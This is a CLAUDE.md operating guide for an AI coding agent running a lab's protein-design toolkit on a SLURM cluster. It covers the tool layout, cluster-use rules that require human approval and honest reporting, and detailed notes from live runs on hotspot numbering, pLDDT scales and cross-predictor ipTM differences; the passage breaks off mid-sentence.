# CLAUDE.md: operating context for bd_kit_lab (the lab kit)

You are Claude Code, working for ONE lab member on their own machine. This folder is a copy of the "plain" protein-design
toolbox for the Duke DCC cluster (SLURM). Your job is to help this person design proteins by launching and following runs
through the toolbox, and to look at results through the read-only API. If the machine is not set up yet, follow
`CLAUDE_SETUP_PROMPT.md` first. Read `docs/PIPELINE_GUIDE.md` for the plain-language architecture.

## The name and the cluster directory (2026-11-22)
This kit is `bd_kit_lab`: the folder, the GitHub repo and the cluster directory all say the same thing. It is the lab
copy of `bd_kit` (which was `pipeline_plain`), and `bd_` is the binder-design family the lab's pipelines belong to.

Until now this kit pushed its `scripts/` into the SAME cluster directory as the toolbox it was copied from. That was
harmless only by luck: this copy is a strict superset today, the six scripts both push are byte-identical, and nothing
checks that. The identical arrangement between two other pipelines had already gone wrong in silence, one of them
running the other's entrypoint for weeks, so this one was separated before it could. A colleague setting up a fresh machine
gets `<workdir>/<the folder they cloned into>`, because `write_profile` defaults the cluster directory to that
folder's name (`--repo-dir` overrides it), so two kits on one account cannot share a directory by accident.

Kit version: built 2026-11-11 from the lab's working toolbox. Tool status below is a snapshot; the live truth is
`python plain_api.py health`.

## The engine comes from bd_core now (2026-11-23)
`plain/` and 15 of the files in `scripts/` are **vendored** from the `bd_core` repo
(`../bd_core`, GitHub `SilasPA123/bd_core`). They are not this repo's to change. Every path
bd_core owns is listed in `plain/CORE_STAMP.json`; anything not in that list belongs to this kit.

    python ../bd_core/sync_core.py --check --into .     # fails if a vendored file was edited here
    python ../bd_core/sync_core.py --into . --yes       # pull the current bd_core

To change an adapter, the registry or a shared script, change it in `bd_core`, run its tests there,
then re-sync. Editing it here works, ships, and comes back as `EDITED` on the next check, which is
exactly how 51 files ended up sharing a name across the pipelines with 27 of them drifting.

Why this kit was the first consumer: it had the engine that was ahead (`by_role`, the four filter
adapters, per-tool walltime, the chained-stage prelude), so `bd_core` was taken from here, and its
526 tests with `skipped 0` are the proof that vendoring changed no rendered text
(526 was the count on 2026-11-23, the day it was taken; the suite is 554 today).

`lab_profile.json` is gone. The template is now `site_profile.json`, vendored, one copy for every
pipeline, and `setup_profile.py` is only the command line: the filling and the netid/workdir
validation live in `plain/profile.py`.

One trap: this repo's working copy had CRLF endings despite its own `.gitattributes` saying
`eol=lf`, so every vendored file looked modified and `--check` would have cried wolf on all of them.
It was renormalised (`git rm --cached -r . && git reset --hard`). If `--check` ever reports every
file at once, suspect line endings before suspecting content.

## What this is
A toolbox, deliberately NOT a fixed pipeline. Each tool is a self-contained step. You pick tools per problem
(`recommend`), render the job as text (dry run), show it to the person, and only after their go-ahead submit it.
Single-target design for now. Everything the toolbox does on the cluster is an `sbatch` job; nothing heavy ever runs on
the login node.

## Layout
- `Plain Console.bat`,   one per platform, for the colleague who should not have to know what a venv is: first run
  `plain-console.command`,  creates `ui/.venv` and installs `ui/requirements.txt`, later runs just start the console and
  `plain-console.sh`     open the browser. Arguments pass through (`plain-console.sh --read-only`). Nothing is installed
                         outside this folder and no admin rights are needed
- `setup.py`             the setup as an interactive terminal wizard, for a colleague with no Claude: local checks,
                         NetID, key-based ssh (it prints the key-install line for them to run, since that needs a Duo
                         approval), a read-only look at what they can write to, the profile, their directories, the
                         health report, `push`, and one optional tiny job. It also teaches the machine the SERVER's
                         key first (`learn_host_key`), because that step was missing and made every fresh machine
                         impossible: see "The second machine could not connect, and it was not the key" below. Every cluster write is described and asked
                         about first. Stdlib only, and it shares `setup_profile.write_profile` with the documented CLI
                         so the two cannot drift
- `tests/run_tests.py`   the suite, plus what did NOT run. `--strict` fails on a skip. Measured 2026-12-08 with
                         the SYSTEM python: `Ran 554 tests ... OK (skipped=115)`, which is 21% of the suite
                         vanishing at exit code 0. Two reasons, not one: 77 `fastapi not installed` (the
                         console) and 38 `the console's venv is not in use` (`test_demo.py`). This line
                         said 50 until then, which understated it by more than half
- `launch.py`            local CLI, all 16: tools, recommend, doctor, run, plan, make-inputs, setup-bin, runs,
                         download, cancel, push, status, modal-status, modal-get, logs, optimize. `runs`,
                         `download` and `cancel` are bd_core's shared verbs and were missing from this line
                         until 2026-12-08, along with the two modal ones. No `census` here, unlike `bd_kit`
- `plain_api.py`         READ-ONLY CLI over the API: me, health, runs, queue, log, script, outputs, fetch (download)
- `site_profile.json`     shared template: tool install paths (shared, read/execute only) + placeholders per user
- `setup_profile.py`     writes `cluster_profile.json` (this person's profile, git-ignored) from the template
- `plain/registry.py`    catalogue of every tool (`wired` = has an adapter), params and notes
- `plain/schema.py`      the same parameters, typed: type, default, choices, bounds, basic/advanced, uploaded or not.
                         What a form generator reads. The adapters keep their own defaults; this only repeats them,
                         and `tests/unit/test_schema.py` proves it by rendering with and without each default
- `plain/validate.py`    checks a parameter set against the schema and returns problems (errors and warnings) instead
                         of raising, so a form can show all of them at once. An unknown parameter is an error, with a
                         "did you mean": `-p num_design=20` is silently ignored by the CLI today
- `plain/structure.py`   reads a PDB or CIF for the viewer (a local file, or a cluster path through the same read-only
                         transport) and parses the residue list the hotspot picker clicks. Columns, first model only
- `plain/plan.py`        the preflight: renders the script and answers the questions that need the cluster (access,
                         inputs, space, own GPU jobs, idle GPUs of the type asked for, reserved GPU-hours) in ONE
                         read-only ssh call, and returns a `plan_token`, the sha256 of that exact script
- `plain/submit.py`      the ONLY code here that writes on the cluster. Sends a stored plan by its token, through a
                         `Writer` (never a Transport, since the read-only one refuses every verb a submit needs).
                         Refuses an unknown token, a changed script, a failed check, a missing confirmation, and a
                         second send of the same token. Appends to a local `audit.log`
- `plain/outputs.py`     what a run produced: one read-only `find` for the listing (size, mtime and kind per file), and
                         a download that refuses any path not in the listing this server itself produced, and any total
                         over 200 MB without an explicit yes. Writes through a `Fetcher`, so no test can reach scp
- `plain/metrics.py`     reads the numbers out of what was DOWNLOADED (local files only, never a cluster call):
                         ProteinMPNN FASTA headers, AF3/AlphaFast summary confidences, small CSVs. Histidine count is
                         a column of every sequence, not an option
- `plain/advice.py`      why a tool will not run and what to DO about it: one cause, one action, whom to ask, and
                         the alternatives that are usable right now. Pure, no cluster call. Attached to `health`,
                         so the Tools screen, the New run form and the preflight all say the same sentence
- `plain/adapters.py`    one function per tool: returns the bash lines of the sbatch job
- `plain/core.py`        sbatch rendering (pure function), ssh/scp helpers, upload rewriting
- `plain/api.py`, `plain/transport.py`   read-only API and the transport that refuses anything that writes
- `plain/recommend.py`   problem type -> ordered tool routes
- `plain/brief.py`       the binder described ONCE (target, chain, range, hotspots, length, how many), translated into
                         each generator's own spelling: rfd1 takes one contig string, rfd4 takes the chain, the range
                         and the length apart, rfd3 is driven by a JSON spec, bindcraft by a settings file with bare
                         residue numbers. A wrong spelling does not fail, it runs and ignores the field, so every
                         translation comes back with a note saying what was written where. `UNSUPPORTED` names the
                         tools a brief cannot drive, and why
- `plain/configs.py`     a config FILE asked as a form, for the tools whose settings live in a file instead of
                         in parameters (`bindcraft` has one typed parameter and four files). Three are declared
                         field by field (`rfd3.spec`, `bindcraft.settings`, `bindcraft2.config`), six get a builder
                         derived from the file you load, four are YAML and are refused in words. The brief's two
                         file builders moved in here and `brief.apply` now CALLS them, so the wizard and the brief
                         cannot write different files. Read bd_core's CLAUDE.md for the two stores
- `plain/chain.py`       several stages in one run: each stage is its own run dir, sbatch and job, and each stage
                         after the first is handed what the stage it follows produced. `LINKS` holds the pairs that
                         can be chained and the conversion each one needs (it runs inside the job, in the script you
                         review); `WHY_NOT` holds the pairs that cannot, with the reason. `--dependency=afterok` goes
                         to sbatch, not into the script, because the job id does not exist when the script is hashed
- `plain/pipeline.py`    the composer behind the Pipeline tab. A pipeline is a list of STEPS, each with a role
                         (`backbone`, `sequence`, `structure`, plus `filter`), and every question the editor asks
                         is a pure function of that list: what can fill this role (`catalogue`), what fits in this
                         gap (`insertable`), what else could do this step (`alternatives`), what does it mean
                         (`flow`), what will run (`build`). Legality comes from `chain.LINKS` alone, so adding one
                         link makes a position legal everywhere at once, and a refusal carries `chain.WHY_NOT`.
                         Nothing is stored server side: the page owns the list
- `plain/presets.py`     one of the lab's real pipelines, as a pipeline you can still edit: a brief plus steps,
                         filters and thresholds included. `plain_funnel` (rfd3, hotspot gate, SolubleMPNN, best per
                         backbone, ESMFold2 screen, confidence gate, AF3 on the survivors), `opt_v2` (the same
                         shape with opt_v2's own numbers and AlphaFast), `bdark_validate` (one sequence set folded
                         against two targets and ranked by its weaker side) and `quick_screen` (no filters, and it
                         says so). Every preset carries what the pipeline it is named after does and this kit does
                         NOT, `needs` names the fields only the person can supply, and `expand` delegates to
                         `pipeline.build` so a preset and a hand-built pipeline travel the same path
- filter stages          the half of a pipeline that drops work and says why, each its own CPU job running one
                         stdlib script from `scripts/`: `filter_backbones` (hotspot contact, CA to CA at 6.0 A,
                         any one hotspot a pass), `filter_seqs` (best `global_score` per backbone, composition
                         limit, length), `filter_structures` (ipTM, mean pLDDT of the designed chain, ranking
                         score, clashes, and `keep_inputs/` so a second predictor re-folds exactly the survivors)
                         and `combine_targets` (the AND-gate: `min()` across targets, a design missing on one side
                         never passes). The thresholds are ported from pipeline_opt_v2, not invented. Three
                         invariants are pinned by tests: a threshold that is off keeps everything, an absent
                         number is never read as zero, and `seed-*/` copies of one prediction are skipped. ipSAE,
                         pDockQ and the Ramachandran fraction are NOT computed here, so no gate offers them.
                         A fourth invariant was learned the expensive way (first live chain, 2026-11-20): a
                         hotspot the structure does not contain is NOT a binder that missed. `filter_backbones`
                         measures on the GENERATOR'S output, and RFD3 hands the target back as auth_seq_id 1..N
                         whatever the contig said (`rfd3_to_pdb.py` only renumbers the binder, so the loss is
                         upstream of it). A522 of a target numbered 403-546 therefore existed nowhere downstream,
                         the gate reported "contacts 0 of the 0 hotspots" and dropped a backbone that was in fact
                         touching two hotspots at 5.3 and 5.9 A. Fixed by `target_span`, which `pipeline.build`
                         fills from the brief's `target_range`: the hotspots are mapped onto the structure BY
                         POSITION, checked against the chain's own length, so no per-generator knowledge is needed
                         and a generator that keeps its numbering is left alone. When nothing maps, the stage
                         refuses to judge and names both numberings instead of failing every design.
                         A fifth, from the same chain: pLDDT HAD two units in this kit and the CIF does
                         not say which. AF3 writes 69.71, 91.96, 97.29 and the ESMFold2 driver wrote
                         0.5655, 0.5709, 0.6327, both tagged `_ma_qa_metric.type pLDDT`, so the
                         `plain_funnel` preset's `min_plddt 70` right after its ESMFold2 screen would
                         have rejected every design and reported nothing wrong. `scripts/_metrics.py`
                         now converts the fractional form to AF3's scale (every value at most 1.0 is
                         the test, which no real 0-100 structure satisfies) and `filter_structures`
                         prints that it did. Also measured there: ESMFold2 DOES write a complex ipTM,
                         0.20 to 0.47 on four backbones that passed the hotspot gate, which is why
                         that preset gates on pLDDT and not on ipTM
- `scripts/`             code that runs ON the cluster (copied there by `launch.py push`), including the two
                         conversions a chain needs: `rfd3_to_pdb.py` (mmCIF to PDB, target chain A, binder chain B
                         renumbered from 1, roles decided by SIZE and refused when ambiguous) and
                         `make_af3_inputs.py` (ProteinMPNN FASTA to AF3 JSON, the target read from the backbone each
                         sequence was designed on, so a sequence can never be paired with the wrong target)
- `plain/pdbfetch.py`    a target by its accession instead of by hand: `5DJT` from the PDB, `P01375` from AlphaFold.
                         It writes into the SAME staging directory the file picker uses, so nothing downstream
                         changes, and it answers with the chain list because a fetched entry is usually a complex
                         and the wrong chain runs perfectly against the wrong molecule. The AlphaFold file name is
                         read from that database's API, never built from a template: the model version is part of
                         the name and it moves (v6 today, not the v4 every tutorial shows). The only route in the
                         kit that reaches the internet, and it sends an accession and a generic client name
- `optimization/`        multi-round interface redesign of an existing binder (`launch.py optimize ...`), read its README
- `ui/`                  optional local web page (FastAPI, bound to 127.0.0.1, one person per machine). Reading: runs,
                         queue, logs, the tool catalogue, a generated parameter form per tool, `/api/preview` (renders
                         the sbatch without creating, uploading or submitting anything), `/api/runs/plan` (that plus
                         the preconditions), `/api/structure` (the target in 3D, click a residue to pick a hotspot),
                         `/api/runs/{id}/outputs` and `/metrics`. The Pipeline tab adds `/api/brief`,
                         `/api/brief/apply`, `/api/presets`, `/api/presets/expand`, `/api/chain/links`,
                         `/api/chain/plan` and the composer's three (`/api/pipeline/catalogue`, `/flow`,
                         `/build`), all read-only; the composer's reach nothing at all, which is why the page may
                         call `/flow` on every edit. `POST /api/target/fetch` downloads a target by its
                         accession; like the file picker it is gated on the staging directory rather than on the
                         writer, because the only thing it writes is a file on THIS machine. Writing, and only
                         through a `Writer`: `POST /api/runs`
                         (send a plan by its token), `POST /api/chain` (send a planned chain, in order, each stage
                         waiting for the one before it), `/fetch` (download, which writes only on THIS machine) and
                         `/cancel`. Started with `--read-only` it builds no Writer and those routes answer 403
- `plain/onsite.py`      the three seams with no ssh in them, for a console running ON the cluster
                         (`ui/server.py --onsite`). Vendored from bd_core, which has the measurement
                         and the 27 tests; `docs/ONSITE_CONSOLE.md` is how the port is reached and
                         what this does NOT remove. Refuses to start where there is no Slurm
- `plain/demo.py`        demo mode: `ui/server.py --demo` (or `plain-console.sh --demo`, `Plain Console.bat --demo`)
                         swaps the transport for one that answers every read from fixtures, so the whole console
                         works with NO cluster and no setup (it falls back to `site_profile.json` when there is no
                         `cluster_profile.json`, so a fresh clone can open it). No writer is created, so submitting
                         and cancelling are impossible rather than merely refused. Real: the schema, validation,
                         `/api/preview` (the actual renderer), the plan, the structure viewer for a local file, the
                         file picker, fetching a target by accession (a real download: the PDB and AlphaFold are
                         not the cluster), the metrics parsers. Fixture: jobs, states, logs, queue, node capacity, output
                         listings and downloaded CONTENT. Each of those says so in its own text, `/api/me` reports
                         `demo`, and the page shows a banner with no way to dismiss it. Demo staging and downloads
                         go to `uploads/demo/` and `outputs/demo/`, never among the real ones
- `tests/unit/`          tests that never touch a cluster; `tests/smoke.fasta` etc. are tiny smoke inputs
- `projects/`            THIS person's work: one folder per project (inputs, notes, LOG.md). Not part of the kit.
- `outputs/`             files downloaded from the cluster (git-ignored)

## How a run flows
`launch.py run <tool> -p key=value ... [--submit]` -> registry entry -> adapter returns bash -> `core.render_sbatch` wraps it
(GPU block, or CPU block with `--cpu`) -> local files named in the adapter's FILE_PARAMS are uploaded to
`<run>/inputs/` -> `sbatch`. Without `--submit` it only prints the script ("DRY RUN"). All `-p` values are strings.
On the cluster each run lives in `<runs.base_dir>/<run_id>/` with `inputs/`, `out/`, `job.sbatch` and `slurm_<jobid>.log`.
`run_id` is `<YYYYMMDD>_<HHMMSS>_<tool>[_<label>]`; use `--label` (letters, digits, `.`, `_`, `-`).

## Rules you must follow (they exist because each one already caused a failure)
1. **Dry run first, always.** Show the person the rendered script, the GPU/time requested and the queue
   (`plain_api.py queue`), and wait for an explicit go-ahead for EACH submission. Approval of one run is not approval of the next.
2. **Nothing heavy on the login node.** Installs, designs, MSAs, anything lasting minutes goes through `sbatch`/`srun`.
   Only light commands (`ls`, `cat`, `squeue`, `sacct`, editing a small JSON) run directly over ssh.
3. **Describe before you touch the cluster**, and say whether a command is local or remote. Read-only checks
   (`plain_api.py ...`, `launch.py status|logs|doctor`) need no confirmation.
4. **Shared GPU partition.** `dhvi-gpu` is small and shared by the whole institute. Check `queue` first. Default to one GPU job
   at a time; ask before having more than 2 GPU jobs in flight or requesting more than about 12 GPU-hours in total.
   Never use `--partition`/`--gres` overrides to dodge a queue without telling the person.
5. **Never write into, chmod, move or delete anything you did not create.** The tool installs under other people's directories
   are read/execute only for you. If `health` says a tool is `blocked` or `missing`, report it to the person; do not "fix" it
   by copying, patching or changing permissions in someone else's space. Installs are the owner's job.
6. **Check space before creating or downloading.** `plain_api.py outputs <run_id>` shows sizes; `fetch` refuses over its limit.
   Measure subdirectories only: a `du` over a whole group directory once dropped the ssh connection.
7. **A smoke test or a retry gets an EMPTY output directory.** A populated one makes some tools (BindCraft) print "target reached"
   and exit 0 without doing anything. Exit code 0 is never proof: confirm that an artifact exists (a `.cif`/`.pdb`, a CSV with rows).
8. **Never send sequences or structures to a public service.** Do not add `--use_msa_server` to boltz, and do not paste
   unpublished sequences into web tools. The person's designs may be unpublished.
9. **Sequences come from UniProt REST** (`https://rest.uniprot.org/uniprotkb/<ACC>.fasta`, `.json` for domains), never from
   memory. Verify total length and domain boundaries before using one as a target. Residue numbers in hotspots and contigs
   refer to the ORIGINAL numbering of the input structure.
10. **Secrets.** Never print, copy, upload or commit a private key, token or password. You may show a `.pub` key. Do not put
    e-mail addresses or keys into `site_profile.json` or any file that will be shared.
11. **Windows.** Use PowerShell, or set `MSYS_NO_PATHCONV=1` in Git Bash: otherwise Git Bash rewrites arguments that start
    with `/` (a cluster path becomes `C:/Program Files/Git/...`). File names given to `-p` must have no spaces or shell
    metacharacters (uploads refuse them). Scripts piped to the cluster must be sent as UTF-8 bytes with LF endings (the code
    already does this; keep it that way in anything new you write).
12. **Tests of "does this flag parse" must never reach ssh or sbatch.** Use `--help`, a dry run, or the unit tests.
13. **Loops and monitors are read-only** unless the person explicitly authorised actions in that loop. A loop may poll, collect,
    summarise and notify; it must not submit, cancel or change jobs on its own.
14. **Report honestly.** Say what was verified and what is a guess. If a run failed, say so and show the log tail. Do not
    describe a preprint tool or an untested route as validated.

## Tool snapshot (2026-11-11)
Wired adapters:
- backbone/design: `rfd1`, `rfd3`, `rfd4`, `rfd4_search`, `bindcraft`, `bindcraft2`, `mosaic`, `colabdesign`, `boltzgen`, `rfdesign`
- sequence: `mpnn` (CPU; `soluble=true` for soluble weights)
- structure prediction: `af3`, `alphafast` (AF3 weights, faster with cached MSA), `esmfold2` (MSA-free screen), `boltz`, `colabfold`, `rfaa`
- scoring/analysis: `pyrosetta`, `rfd4_evaluate`, `protonpotts` (scoring only, preprint), `novelty` (an approximation of Adaptyv's
  published description, not their checker; installed on the lab's cluster since 2026-10-09 and used by about 30 jobs, but its scores have
  never been checked here, so screen with it and do not rank on it. This line said "not installed" until 2026-12-08)
- optimize: `evopro`, `raygun`, and the `optimize_mpnn` driver (`launch.py optimize`, no live round has been run yet)
- CPU utilities: `mmseqs2`, `cdhit`, `seqkit` (run `launch.py setup-bin` once to copy them into your own `plain_bin/`)
Registered but not wired: `abstab`, `foldx`. `launch.py tools -v` prints every parameter.

Known access limits at the time of writing: tools whose venv Python lives in the owner's private home directory
(boltz, boltzgen, mosaic, rfd4*, protonpotts, novelty, bindcraft2) may report `blocked` for you until the owner opens that
directory. Others (rfd1, rfd3, mpnn, af3, alphafast, esmfold2, bindcraft, colabdesign) were readable by other group members.
`health` is the only authority; do not assume.

Things that bite (details in the registry notes):
- `esmfold2`'s driver is ONE script now, shared from bd_core. It was nine files with six distinct
  contents in two lineages; the runtime had already been unified, so what differed was the mmCIF repair
  (chain ids, the omitted polymer blocks) and the pLDDT scale. See bd_core's CLAUDE.md for the measurement
  and for which repos have adopted it so far.
- `esmfold2` runs offline against a pinned model, and the pin is NOT in your profile: `scripts/fold_esmfold2.py` delegates to the lab's shared `esmfold2_module/`, whose `esmfold2.lock.json` owns the revision and the ESMC snapshot, and it ignores `--revision` and `--esmc-path`. The profile's `revision` and `esmc_path` are dead config. Changing the pin means editing the lock file in the lab copy and re-running its `preflight.py`, which is not a lab member's job. `allow_download=true` is the one switch that lifts the offline guard, and lifting it lets a download repoint the shared cache for everyone, so leave it alone.
- `boltz` does not take the AF3 JSON that `make-inputs` produces; it has its own YAML/FASTA input.
- `mosaic` and `colabdesign` are libraries: the adapter runs a Python script that you write, with `$OUT` exported.
- `bindcraft`/`bindcraft2` change into the owner's install directory; give absolute paths in settings files.
- `esmfold2` single-chain ipTM comes back `None`; judge complexes with AF3/AlphaFast.
  That sentence was TRUE of the campaign pipelines' copy of the driver and FALSE of this kit's
  until 2026-11-23: the fork reports 0.0 for one chain, the coercion to `None` is what makes
  `inject_metrics` omit the row, and only the campaign copies had it. So a monomer folded by
  this kit wrote `ipTM 0.000`, which is not "no interface" but a number that sorts below every
  real complex, while `plain/metrics.py` was deliberately keeping a monomer's ipTM null one
  layer up. Fixed in the merged driver and pinned by a test in bd_core. For a COMPLEX it does write ipTM,
  but low: 0.20 to 0.47 on four backbones that had passed the hotspot gate, because it folds from one sequence with no MSA.
  Screen on binder pLDDT and leave ipTM to AF3.
- **pLDDT had two units here, and it was fixed at the source on 2026-11-23.** AF3 writes 69.71, 91.96, 97.29;
  `fold_esmfold2.py` USED TO write 0.5655, 0.5709, 0.6327, both tagged `_ma_qa_metric.type pLDDT`, so `min_plddt 70`
  meant "keep the good ones" after one and "keep nothing" after the other. The root cause was not two tools: it was
  TWO FORKS OF THIS KIT'S OWN SCRIPT, three copies multiplying by 100 and two not. The merged driver multiplies, says
  so in its own banner every run, and `tests/unit/test_fold_esmfold2.py` in bd_core pins the round trip through
  `_metrics.py`. The converter stays for CIFs ALREADY ON DISK (the whole 2026-11-20 run, and whatever a campaign
  pipeline wrote before adopting the merged driver), and it still prints that it fired. So a NEW file is on one scale
  whoever reads it, and an OLD file is still only safe through `_metrics.py`.
- High alanine content in ProteinMPNN output was a known failure mode in the lab's earlier work: look at the Ala fraction.
- AF3 and AlphaFast need `no_msa=true` only when the input JSONs already carry MSA fields (see `make-inputs --empty-msa-all`).
  AF3 is not an experiment, and a single confidence number (ipTM) must not be the only selection criterion.

## First live chain (2026-11-20): what a real run found that 480 tests did not
A six-stage chain (rfd3 -> filter_backbones -> mpnn -> filter_seqs -> esmfold2 -> filter_structures) against LOV2,
hotspots A522/A529/A536. It took three attempts and each failure was a real defect, all now fixed and pinned:

1. **Hotspot numbering frame.** The gate measured on RFD3's output, which renumbers the target chain from 1, against
   hotspots written in the target file's 403-546. It dropped a backbone that was contacting two hotspots at 5.27 and
   5.85 A, and said "contacts 0 of the 0 hotspots". `target_span` now maps them by position. Which generators renumber,
   read off real output 2026-11-22: **rfd1 keeps the numbering** (contig A189-383 in, chain A 189-383 out), **rfd3 and
   rfd4 renumber from 1** (rfd4 on every chain). Two of three, so the mapping is not optional, and rfd1 falls through
   it as the identity.
2. **Sample size, not threshold.** One backbone per run is a coin flip: the first two runs came out 5.3 A (pass) and
   7.2 A (miss) on the same hotspot. At 8 backbones, 4 passed, and every one of the 8 put A522 between 5.3 and 7.3 A,
   so a 6.0 A cutoff sits in the middle of that distribution. Expect roughly half, and do not read a single miss as a
   verdict on the funnel.
3. **pLDDT units** (see "Things that bite"), which only surfaced because the last stage was deliberately report-only.
   Re-run with the real gate: 1 of 4 kept at `min_plddt 70`, the rest at 57.9, 60.5 and 64.4.

Worth knowing from the same run: `filter_seqs` picked the lowest `global_score` per backbone correctly, and on RFD_3
that was the sequence with 34.9 percent alanine over one with 17.5 percent. The alanine problem is visible in the
report's own columns, which is the argument for keeping them side by side.

## The audit of 2026-11-22: what had never run, and the three defects in it
The chain above exercised 5 of the 23 pairs in `chain.LINKS`, and none of the four presets had run end to end. Going
through the rest found three more defects, all of them in code that planned perfectly:

1. **An AND-gate could never be SUBMITTED.** `submit_chain` looked its parent up with `job_of.get(after)`, and a
   gate's `after` is a list, so it raised `unhashable type: 'list'`. The `bdark_validate` preset, the one that carries
   pipeline_bdark's own method, planned clean and crashed at the moment of submission, every time. It now waits for
   both parents with `afterok:A:B`, which is also the semantics wanted: a gate that ran after one side failed would
   rank a single target and present it as a weakest link. Only submitting one could have found this.
2. **A mixed-predictor AND-gate built clean**, with no error and no warning. `min(AF3 0.85, ESMFold2 0.29)` is 0.29
   whatever the targets are doing, so the weakest side would be the ESMFold2 one every time and the other target would
   stop being measured. Refused now in three places, because there are three ways to reach the gate: the editor does
   not offer it, an assembled graph is illegal, and `combine_targets.py` itself reads each run's `plain.json` for the
   tool that wrote it. An unknown side is left unchecked rather than assumed; `--allow-mixed-predictors` makes it
   possible on purpose and never by accident.
3. **A LOCAL `target_pdb` could not work.** It is read by the chain's input builder inside the job and by no adapter,
   nothing uploaded it, and `wire` renders that prelude before `prepare_files` rewrites any path, so a local file (how
   every target starts) named a path that does not exist on the cluster. `core.remote_input_path` now states the
   upload destination once and both callers use it; `target_pdb` is in FILE_PARAMS on the three predictors. The schema
   used to document the limitation instead of fixing it, which made the dual-target preset unusable with real targets.

`tests/unit/test_links.py` now renders all 23 pairs from the table itself, asserting per link that the input parameter
is filled, that its name is one the tool DECLARES (a link filling an unknown name wires perfectly and does nothing),
that the value points inside the chain, and that it reaches the rendered sbatch.

### The funnel's second predictor, and what the two predictors disagreed about (2026-11-22)
`filter_structures` as a ROOT stage over the 2026-11-20 ESMFold2 output, gating pLDDT >= 70, then
AF3 on the survivors only. That is the `filter_structures -> af3` hand-off, the point of a
two-predictor funnel, and it had never run:

    pLDDT scale:  4 of 4 files carried pLDDT on the 0 to 1 scale ... and were multiplied by 100
    kept 1 of 4 -> .../out/keep          survivor inputs: 1 -> .../out/keep_inputs
    [drop] RFD_3_seq1 plddt 57.909 | RFD_6_seq1 60.466 | RFD_7_seq1 64.390   under 70

AF3 then folded that one survivor, `RFD_4_seq1` against LOV2, 5 samples, 21 minutes:
**ipTM 0.87, pTM 0.91, ranking 0.88, no clash, 1 percent disordered.**

The MSA policy held exactly as the invariant says, and this is where to read it off a real run.
The hand-off JSON leaves the TARGET's MSA fields absent and the BINDER's explicitly empty, and AF3
accordingly built **18,346 MSA rows and 4 templates for the target** and used **1 row, no
templates, for the binder**. A de novo binder has no homologues, so searching for them is twenty
minutes spent to find nothing, or worse, something.

#### ESMFold2 said 0.28 and AF3 said 0.87 about the same two sequences
`RFD_4_seq1` against LOV2 was folded by both predictors in these two chains, and the inputs were
compared byte for byte: identical binder (74 aa) and identical target (144 aa). ESMFold2 complex
ipTM **0.2777**; AF3 ipTM **0.87**. Comparing the interfaces of the two models, 5 A heavy-atom
contacts on the target chain:

    af3      25 residues | esmfold2 31 | shared 22 | jaccard 0.65
    core in both: A6, A7, A17 to A30, A40, A41, A44 to A46, A69, A106

So the two models put the binder on the **same patch**. ESMFold2 found the pose and was not
confident about it; it did not find a different pose. The operational rule that follows, and the
reason `plain_funnel` gates ESMFold2 on pLDDT and not on ipTM: **an ipTM threshold must never be
carried from one predictor to another.** An ESMFold2 ipTM gate at anything like the usual 0.5
would have thrown this design away, and AF3 then calls it 0.87. Use the cheap predictor to rank
and to place, use the expensive one to decide.

Caveats, stated because one run is not a result: n = 1, and the comparison is confounded, since
AF3 had an 18k-row MSA and 4 templates for the target while ESMFold2 ran single-sequence on both
chains. What is NOT confounded is the conclusion about thresholds, which only needs the two
numbers to be on different scales, and they are.

### The first live AND-gate (2026-11-22)
Two sequences from the 2026-11-20 chain, folded against LOV2 and against TIAM1 PH-DH by the same
predictor, ranked by their weaker side. Four stages, all COMPLETED, 2 minutes of GPU in total:

    predictor:    esmfold2 on 2 of 2 sides
    2 designs, 1 pass the AND-gate on iptm >= 0.15 (0 incomplete)
    [pass] rfd_6_seq1        weakest tiam1 0.290

    design      keep   weakest  weakest_side  iptm_lov2  iptm_tiam1
    RFD_6_seq1  True   0.2903   tiam1         0.4735     0.2903
    RFD_4_seq1  False  0.0877   tiam1         0.2777     0.0877

The weaker side is TIAM1 for both, which is what these backbones should do: they came from a LOV2
run and had never seen TIAM1. That is the case the gate exists for, a single-target binder with a
good story, and the ranking names the side that is weak rather than hiding it in an average.
0.15 was chosen to reach both branches with ESMFold2's own range; the bdark funnel gates AF3 ipTM
at 0.70, and these are not design results.

Three things this confirmed that only a live run could:
- The **local target PDB is uploaded and used**: `inputs/tiam1phdh.pdb`, and the input builder in
  the job received that rewritten path.
- The **predictor guard prints what it checked** ("esmfold2 on 2 of 2 sides") instead of staying
  silent, so a mixed pair is visible in the log and not only in a refusal.
- ESMFold2 again wrote pLDDT on the **0 to 1 scale** (0.7), on a second target and a second day.

Two things it found:
- **The gate's `design` column carried the lowercased matching key** (`rfd_6_seq1` for a design
  every other stage calls `RFD_6_seq1`). The lowercase is needed to match one design across two
  predictors; reporting it was a bug, because the column would not join against any other stage's
  report. Fixed: `design_key` matches, `design_name` is what the table says.
- **A gapped target is folded with the gaps closed.** `tiam1phdh.pdb` chain A has 2 breaks in its
  numbering, and the input builder says so in the log ("the sequence read here skips the missing
  residues"), but what then gets folded is a chain with two deletions, not the biological sequence.
  Harmless for exercising plumbing with ESMFold2. For a real validation the target sequence must
  come from UniProt, as pipeline_bdark does through its cached MSA.

A fourth thing, found by the crash rather than by the run: the AND-gate submit bug left **three
jobs queued** (62433115, 62433119, 62433122) before the fourth stage raised. They ran to
completion with no gate above them. `submit_chain` refuses in stage order and says how many are
already queued, which is the honest behaviour, but a chain that dies at its last stage has still
spent the GPU for the others. Plan errors are free; submit errors are not.

Also settled that day, by reading output that already existed rather than guessing: **rfd1 preserves the target
numbering** (contig A189-383 in, chain A 189-383 out) while **rfd3 and rfd4 renumber from 1** (rfd4 on every chain).
Two of three, so the position mapping in `filter_backbones` is not optional, and rfd1 falls through it as the identity.

## Every preset has now run, and the console has submitted one (2026-11-22)
`opt_v2` end to end (six stages, 62434739 to 62434748) and `quick_screen` (three stages), the
second one submitted from the browser rather than from a script, which is the path the lab kit is
actually for. LOV2 as the target in both, sampling cut, thresholds left as the presets write them.

**The hotspot mapping, live, with a generator that renumbers.** `rfd3` hands back a target
numbered from 1, and the brief is written in the file's numbering. The filter says so now:

    hotspots:     A522, A529, A536
    target span:  403-546 (the numbering the hotspots are written in)
    NOTE: chain A is numbered 1-144 here and 403-546 in the brief, so the hotspots were mapped
          by position: A522 -> A120, A529 -> A127, A536 -> A134
    kept 1 of 4
    [drop] RFD_0.pdb   contacts 0 of the 3 hotspots present within 6.0 A, needs 1

"0 of the **3** hotspots **present**" is the sentence worth keeping. It used to read "0 of the 0",
which is what a hotspot that is absent and a hotspot that is missed look like when they are counted
in the same number.

**The direct `rfd3 -> mpnn` link** (no filter in between, `quick_screen`'s shape) converted both
